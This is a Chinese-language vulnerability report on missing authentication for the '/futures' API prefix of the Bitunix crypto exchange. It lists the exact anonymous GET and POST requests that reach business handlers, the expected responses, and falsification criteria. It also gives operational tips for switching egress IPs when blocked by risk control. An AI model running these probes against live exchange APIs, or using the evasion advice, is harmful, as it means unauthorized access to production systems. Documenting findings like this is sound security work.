# Bitunix 第三个 /futures 前缀（FE_COV_API）缺失登录门

> 归类：unauthorized / broken-access-control + missing-authentication
> 严重度：medium（鉴权控制缺失；未取得个人数据面、未观察到写入）
> 受影响宿主：`https://api.unixcrypto.net`（白标实测）；`https://api.bitunix.com` 同路径同后端等价（匿名同 code0）

## 1. 背景与定位

Bitunix App（entry.js）的前缀表里有多个独立部署：

| 前缀 | 归属 | 既有 KB |
|---|---|---|
| `/app` | legacy App 内层命名空间 | KB 1096 |
| `/futures-toc-core` | futures-toc-core 服务 | KB 1050 |
| `/futures-demo` | futures-demo 服务 | KB 1074 |
| `/futures` | **本条的第三个独立 futures 部署（FE_COV_API）** | 本条 |

本条的缺陷与上述条目**同源但不同部署**：登录拦截器采用「**Token 头存在才校验**」的写法，匿名请求被排除在登录拦截器之外。判定不能从其他前缀互推，必须在 `/futures` 前缀上单独验证。

## 2. 前置条件

- `api.unixcrypto.net:443` 可达（或 `api.bitunix.com` 同路径）。
- **零账号 / 零 Token / 零 Cookie**。
- 本机有 TUN / fake-IP / 全局代理时：
  - `curl` 必须加 `--noproxy '*'`；
  - `requests` 设 `trust_env=False` + `verify=False`；
  - 否则可能拿到代理拦截页，造成假判。
- 逐发间隔 ≥ 1.5s（实测 1.6s）。
- 只发空体 / 不存在的字段名；不要对真实第三方账号做写入实验。

## 3. 复现步骤（四步判据，缺一不可）

### 第 1 步 · 正控基线（证明通道与应用正常，不是 WAF 页）

```http
GET /futures-toc-core/api/private/v1/stop-profit-loss/pending HTTP/1.1
Host: api.unixcrypto.net
```

期望：`200 / 36B / sha16=0e60339639f68064 / {"code":"10021", ...}`

> 若这一步拿不到 200 + 应用层 code，先解决出口/代理问题，不要往下判。

### 第 2 步 · 读面缺门：匿名拿 code0 业务数据

```http
GET /futures/user/collection/queryV2 HTTP/1.1
Host: api.unixcrypto.net
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0
Accept: application/json, text/plain, */*
```

（**无 Token / 无 Cookie**）

期望：

```
HTTP 200 / 62306B / sha16=e4646561f041ecfb
{"code":"0","data":{"collectList":[],"recommendList":[ ...127 条 symbol/base/quote/费率... ]},"msg":"Success"}
```

同族旧版读面同样成立：

```http
GET /futures/user/collection/query HTTP/1.1
Host: api.unixcrypto.net
```

期望：`200 / 164955B / sha16=a0849eb5a62a8868 / code0`（symbolList / symbolVOS 各 326 条）。

跨宿主对照：`GET https://api.bitunix.com/futures/user/collection/queryV2` 匿名同样回 code0（实测 61544B）。

### 第 3 步 · 证明是「Token 头存在才校验」

```http
GET /futures/user/collection/queryV2 HTTP/1.1
Host: api.unixcrypto.net
Token: 9f2c1a7b3e5d4068ab7c9d1e2f3a4b5c
```

（随机 32hex，无真实账号）

期望：`200 / 77B / sha16=ecf6022e822d71cb / {"code":"10002","msg":"Invalid or expired token"}`

```http
GET /futures/user/collection/queryV2 HTTP/1.1
Host: api.unixcrypto.net
Token:
```

（空串）

期望：`200 / 62306B / sha16=e4646561f041ecfb` —— **与匿名响应逐字节同形**。

> 结论：校验分支是「Token 头存在且非空才校验」，缺失/空值即被放行，不是「校验失败但放行」。

### 第 4 步 · 写语义 handler：匿名越过 DTO 校验抵达业务层

```http
POST /futures/stopProfitLoss/position/create HTTP/1.1
Host: api.unixcrypto.net
Content-Type: application/json
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0
```

空体 `{}`：

期望：`200 / 51B / sha16=d18df30fd234e462 / {"code":"2","msg":"must not be nullmust not be null"}`

语义无效 DTO（不存在的 positionId/symbol、价格为 0）：

```json
{"positionId":"__NOTEXIST__","symbol":"__NOTEXIST__","stopProfitPrice":"0","stopLossPrice":"0"}
```

期望：`200 / 43B / sha16=7360f22d57c2639e / {"code":"1","msg":"A system error occurred."}`

> 说明已越过 DTO 空值校验，进入业务处理层。

同体加随机 Token：

```http
POST /futures/stopProfitLoss/position/create HTTP/1.1
Host: api.unixcrypto.net
Content-Type: application/json
Token: 9f2c1a7b3e5d4068ab7c9d1e2f3a4b5c
```

期望：`200 / 77B / {"code":"10002","msg":"Invalid or expired token"}` —— 带 Token 反而被拒，确认是**无凭据绕过**而非统一放行。

`OPTIONS /futures/stopProfitLoss/position/create` 回 `Allow: POST,OPTIONS`，可作路由存在的旁证。

## 4. 证伪条件（任一出现即结论改变）

1. 同一无凭据请求换出口 / 换 UA 后回 `10002` / `10021`；
2. 随机 32hex Token 与匿名响应同形（则不存在「Token 存在才校验」）；
3. 空 Token 头回 `10002` 而匿名回 `code0` 的分叉消失；
4. queryV2/query 匿名回包出现 `userId` / `showId` / 非空 `collectList` 等个人字段，或随 `uid` / `userId` 参数分叉（则应升级为 IDOR / 个人数据泄露）。

实测四条均未出现，故「缺门」成立；第 4 条未出现同时意味着**未取得匿名个人数据面**。

## 5. 影响边界（如实）

- `queryV2` / `query` 匿名回包是全局推荐列表 + 空自选，与登录态会话响应逐字节同形，**不含任何用户/账户字段** ⇒ 无个人数据泄露、无 IDOR。
- `uid=...` / `userId=...` 参数不被消费（逐字节同形）⇒ 不是越权查他人数据。
- 写 handler 匿名仅抵达业务层并回通用 system error，未提交任何可生效字段、未观察到写入或状态变更 ⇒ **不主张资金影响**。
- 结构性结论：`FE_COV_API=/futures` 与 `/app`、`/futures-toc-core`、`/futures-demo` 同属「Token 头存在才触发校验」的模板级鉴权缺陷，匿名请求被排除在登录拦截器之外。

## 6. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 回 HTML 拦截页 | TUN/全局代理拦截，加 `--noproxy '*'` / `trust_env=False` |
| 一律 10002 | 出口 IP 被风控，换干净出口；并做「随机 Token vs 匿名」分叉对照 |
| 404 / 路径异常 | 前缀写错，确认是 `/futures/...` 而非 `/futures-toc-core`、`/futures-demo`、`/app` |
| 429 / 超时 | 逐发间隔太短，放慢到 ≥1.5~1.6s |
| 把 code1/code2 当写入成功 | 它们只证明到达业务层，需回读确认是否产生状态变更 |

## 7. 证据存档

- 时间：2026-11-09 21:0x~21:3x (+08)
- 客户端：Windows + python313 requests（`verify=False`），SOCKS5H 出口 `184.181.217.206:4145`（ipify 校验）
- 原始逐发：`D:\Atrex\ARTEX\ARTEX\app\data\tasks\1\i-futures3\{p1.jsonl,p2.jsonl,p3.jsonl}` + `egress.txt`，共 21 发